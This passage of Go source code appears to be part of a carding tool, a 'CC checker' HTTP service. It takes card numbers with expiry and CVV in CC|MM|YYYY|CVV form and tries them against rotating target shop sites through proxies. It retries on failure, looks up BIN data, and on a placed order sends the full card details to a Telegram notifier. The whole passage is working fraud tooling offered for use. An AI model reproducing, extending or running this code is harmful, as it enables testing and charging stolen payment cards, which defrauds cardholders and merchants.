						return processCardFull(cc, mes, ano, cvv, siteURL, physProd, proxyStr, true)
					}
				}
				return CheckResult{false, "No delivery available (site ships locally only)", gateway, totalPrice, currency}
			}

			if firstCode == "" {
				if code != "" {
					firstCode = code
				} else if locMsg != "" && locMsg != "<nil>" {
					firstMsg = locMsg
				}
			}
		}
		if firstCode != "" {
			return CheckResult{false, sanitizeMsg(extractCleanResponse(firstCode)), gateway, totalPrice, currency}
		}
		if firstMsg != "" {
			return CheckResult{false, sanitizeMsg(extractCleanResponse(firstMsg)), gateway, totalPrice, currency}
		}
		return CheckResult{false, sanitizeMsg(extractCleanResponse(submitText)), gateway, totalPrice, currency}

	case "Throttled":
		return CheckResult{false, "THROTTLED", gateway, totalPrice, currency}

	default:
		return CheckResult{false, extractCleanResponse(submitText), gateway, totalPrice, currency}
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// JSON navigation helpers
// ─────────────────────────────────────────────────────────────────────────────

func navMap(m interface{}, keys ...string) map[string]interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	for _, k := range keys {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	return cur
}

func navSlice(m interface{}, keys ...string) []interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	last := keys[len(keys)-1]
	for _, k := range keys[:len(keys)-1] {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	sl, _ := cur[last].([]interface{})
	return sl
}

func deepCopyMap(m map[string]interface{}) map[string]interface{} {
	b, err := json.Marshal(m)
	if err != nil {
		return map[string]interface{}{}
	}
	var out map[string]interface{}
	if err := json.Unmarshal(b, &out); err != nil || out == nil {
		return map[string]interface{}{}
	}
	return out
}

// ─────────────────────────────────────────────────────────────────────────────
// CC parser
// ─────────────────────────────────────────────────────────────────────────────

type CCData struct {
	CC, Mes, Ano, CVV string
}

func parseCCString(s string) (CCData, error) {
	parts := strings.Split(strings.TrimSpace(s), "|")
	if len(parts) != 4 {
		return CCData{}, fmt.Errorf("invalid CC format -- use: CC|MM|YYYY|CVV")
	}
	return CCData{
		CC:  strings.TrimSpace(parts[0]),
		Mes: strings.TrimSpace(parts[1]),
		Ano: strings.TrimSpace(parts[2]),
		CVV: strings.TrimSpace(parts[3]),
	}, nil
}

// ─────────────────────────────────────────────────────────────────────────────
// Site list management & HTTP API server
// ─────────────────────────────────────────────────────────────────────────────

func loadSitesFromEnvOrFile() []string {
	if raw := strings.TrimSpace(os.Getenv("SITES")); raw != "" {
		var list []string
		for _, item := range strings.Split(raw, ",") {
			t := strings.TrimSpace(item)
			if t != "" {
				list = append(list, t)
			}
		}
		if len(list) > 0 {
			return list
		}
	}
	if data, err := os.ReadFile("sites.txt"); err == nil {
		var list []string
		for _, line := range strings.Split(string(data), "\n") {
			t := strings.TrimSpace(line)
			if t != "" && !strings.HasPrefix(t, "#") {
				list = append(list, t)
			}
		}
		if len(list) > 0 {
			return list
		}
	}
	return nil
}

func setSites(newSites []string) {
	sitesMu.Lock()
	defer sitesMu.Unlock()
	copied := make([]string, len(newSites))
	copy(copied, newSites)
	sites = copied
	sitesAtom.Store(copied)
}

func getSites() []string {
	if v := sitesAtom.Load(); v != nil {
		if sl, ok := v.([]string); ok && len(sl) > 0 {
			return sl
		}
	}
	sitesMu.RLock()
	defer sitesMu.RUnlock()
	out := make([]string, len(sites))
	copy(out, sites)
	return out
}

func pickSite(override string) string {
	if strings.TrimSpace(override) != "" {
		return strings.TrimSpace(override)
	}
	sl := getSites()
	if len(sl) == 0 {
		return ""
	}
	return sl[mrand.Intn(len(sl))]
}

func writeJSON(w http.ResponseWriter, status int, payload interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(payload)
}

func handleCheck(w http.ResponseWriter, r *http.Request) {
	select {
	case workerSem <- struct{}{}:
	default:
		writeJSON(w, http.StatusServiceUnavailable, map[string]interface{}{
			"success":  false,
			"response": "WORKER_POOL_FULL",
		})
		return
	}
	activeWorkers.Add(1)
	defer func() {
		activeWorkers.Add(-1)
		<-workerSem
	}()

	q := r.URL.Query()
	ccParam := strings.TrimSpace(q.Get("cc"))
	if ccParam == "" {
		for k := range q {
			if strings.Contains(k, "|") {
				ccParam = k
				break
			}
		}
	}
	proxyParam := strings.TrimSpace(q.Get("proxy"))
	siteParam := strings.TrimSpace(q.Get("site"))

	ccData, err := parseCCString(ccParam)
	if err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]interface{}{
			"success":  false,
			"response": err.Error(),
		})
		return
	}

	targetSite := pickSite(siteParam)
	if targetSite == "" {
		writeJSON(w, http.StatusBadRequest, map[string]interface{}{
			"success":  false,
			"response": "No target site configured (set SITES env, sites.txt, or ?site=)",
		})
		return
	}

	var lastRes CheckResult
	for attempt := 0; attempt < maxRetries; attempt++ {
		siteToTry := targetSite
		if siteParam == "" && attempt > 0 {
			if alt := pickSite(""); alt != "" {
				siteToTry = alt
			}
		}
		lastRes = processCard(ccData.CC, ccData.Mes, ccData.Ano, ccData.CVV, siteToTry, proxyParam)
		if lastRes.Success {
			binInfo := binLookup(ccData.CC)
			if lastRes.Response == "ORDER_PLACED" {
				tgNotifyCharged(ccData.CC, ccData.Mes, ccData.Ano, ccData.CVV, lastRes.Gateway, lastRes.Price, lastRes.Currency, siteToTry, binInfo)
			}
			writeJSON(w, http.StatusOK, map[string]interface{}{
				"success":  lastRes.Success,
				"response": lastRes.Response,
				"gateway":  lastRes.Gateway,
				"price":    lastRes.Price,
				"currency": lastRes.Currency,
				"bin":      binInfo,
			})
			return
		}
		if !strings.Contains(strings.ToLower(lastRes.Response), "couldn't complete") &&
			!strings.Contains(strings.ToLower(lastRes.Response), "timeout") &&
			!strings.Contains(strings.ToLower(lastRes.Response), "429") {
			break
		}
	}

	writeJSON(w, http.StatusOK, map[string]interface{}{
		"success":  lastRes.Success,
		"response": lastRes.Response,
		"gateway":  lastRes.Gateway,
		"price":    lastRes.Price,
		"currency": lastRes.Currency,
	})
}

func handleBin(w http.ResponseWriter, r *http.Request) {
	bin := strings.TrimSpace(r.URL.Query().Get("bin"))
	if bin == "" {
		pathParts := strings.Split(strings.Trim(r.URL.Path, "/"), "/")
		if len(pathParts) >= 2 && pathParts[0] == "bin" {
			bin = pathParts[1]
		}
	}
	info := binLookup(bin)
	writeJSON(w, http.StatusOK, info)
}

func handleSites(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet:
		sl := getSites()
		writeJSON(w, http.StatusOK, map[string]interface{}{
			"count": len(sl),
			"sites": sl,
		})
	case http.MethodPost:
		var body struct {
			Sites []string `json:"sites"`
		}
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]interface{}{"error": "invalid JSON"})
			return
		}
		setSites(body.Sites)
		writeJSON(w, http.StatusOK, map[string]interface{}{"count": len(body.Sites)})
	default:
		w.WriteHeader(http.StatusMethodNotAllowed)
	}
}

func handleHealth(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, http.StatusOK, map[string]interface{}{
		"status":         "ok",
		"uptime_sec":     int(time.Since(apiStartTime).Seconds()),
		"active_workers": activeWorkers.Load(),
		"max_workers":    maxWorkers,
		"sites_loaded":   len(getSites()),
	})
}

func main() {
	mrand.Seed(time.Now().UnixNano())
	if initialSites := loadSitesFromEnvOrFile(); len(initialSites) > 0 {
		setSites(initialSites)
	}

	addr := strings.TrimSpace(os.Getenv("LISTEN_ADDR"))
	if addr == "" {
		addr = "0.0.0.0:8081"
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/", handleCheck)
	mux.HandleFunc("/bin", handleBin)
	mux.HandleFunc("/bin/", handleBin)
	mux.HandleFunc("/sites", handleSites)
	mux.HandleFunc("/health", handleHealth)

	srv := &http.Server{
		Addr:              addr,
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
		WriteTimeout:      60 * time.Second,
		IdleTimeout:       120 * time.Second,
	}

	go func() {
		log.Printf("listening on %s", addr)
		if err := srv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			log.Fatalf("server error: %v", err)
		}
	}()

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)
	<-stop

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	_ = srv.Shutdown(ctx)
}